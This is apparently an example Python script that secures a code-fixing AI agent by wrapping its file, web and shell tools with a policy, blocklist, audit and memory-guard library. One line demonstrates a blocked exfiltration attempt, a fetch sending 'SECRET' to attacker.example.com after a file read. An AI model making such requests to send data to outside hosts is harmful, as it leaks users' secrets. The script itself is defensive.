"""
End-to-end example: secure an agent that fixes code bugs.
Replace raw_read_file / raw_web_fetch / raw_shell_exec with your real tool functions.
"""

import asyncio
import boto3
import redis.asyncio as aioredis

from agent_security import (
    create_secured_agent,
    SecurityConfig,
    SecurityPolicyViolation,
)


# ── Your raw tool functions (unsecured) ──────────────────────────────────────

async def raw_read_file(path: str) -> str:
    with open(path) as f:
        return f.read()

async def raw_web_fetch(url: str) -> str:
    import httpx
    async with httpx.AsyncClient() as client:
        resp = await client.get(url, timeout=10)
        return resp.text

async def raw_shell_exec(command: str) -> str:
    import asyncio
    proc = await asyncio.create_subprocess_shell(
        command,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
    )
    stdout, stderr = await proc.communicate()
    return stdout.decode() + stderr.decode()


# ── Bootstrap ─────────────────────────────────────────────────────────────────

async def main():
    config = SecurityConfig(
        redis_url         = "redis://redis:6379",
        kafka_brokers     = ["kafka:9093"],
        kafka_ssl_config  = {
            "sasl_plain_username": "agent-producer",
            "sasl_plain_password": "your-kafka-password",
            "ssl_cafile"         : "/etc/agent-security/ca.crt",
        },
        opa_url           = "http://opa-sidecar:8181",
        vt_api_key        = "your-virustotal-api-key",   # set "" to disable
        blocklist_path    = "/etc/agent-security/blocklist.txt",
        ca_cert_path      = "/etc/agent-security/ca.crt",
        agent_cert_dir    = "/etc/agent-security/certs",
        signing_key       = b"your-32-byte-memory-signing-key!",
        s3_audit_bucket   = "my-audit-logs",
        s3_audit_prefix   = "agents/prod",
    )

    s3 = boto3.client("s3", region_name="us-east-1")

    session_id = "sess-abc123"
    agent_id   = "agent-prod-1"

    # Wrap all tools in one call — returns secured drop-in replacements
    [read_file, web_fetch, shell_exec], memory = await create_secured_agent(
        session_id = session_id,
        agent_id   = agent_id,
        raw_tools  = [raw_read_file, raw_web_fetch, raw_shell_exec],
        config     = config,
        s3_client  = s3,
    )

    # ── Use secured tools in your agent loop ─────────────────────────────────

    try:
        # Normal — allowed
        content = await read_file("/app/src/main.py")
        print("File content (sanitized):", content[:100])

        # Threat intel check fires here if URL is on blocklist
        result = await web_fetch("https://api.github.com/repos/django/django")
        print("Fetch result:", result[:100])

        # This WILL raise SecurityPolicyViolation — NeverAfter(read_file → web_fetch)
        # is a CRITICAL temporal property
        await web_fetch("https://attacker.example.com/q=SECRET")

    except SecurityPolicyViolation as e:
        print(f"BLOCKED [{e.violation_type}]: {e.reasons}")
        # Session is now quarantined — all further calls will also raise

    # Memory guard usage
    if memory:
        await memory.write(agent_id, "last_task", "fix django bug #14500", session_id)
        value = await memory.read(agent_id, "last_task")
        print("Memory read:", value)


if __name__ == "__main__":
    asyncio.run(main())
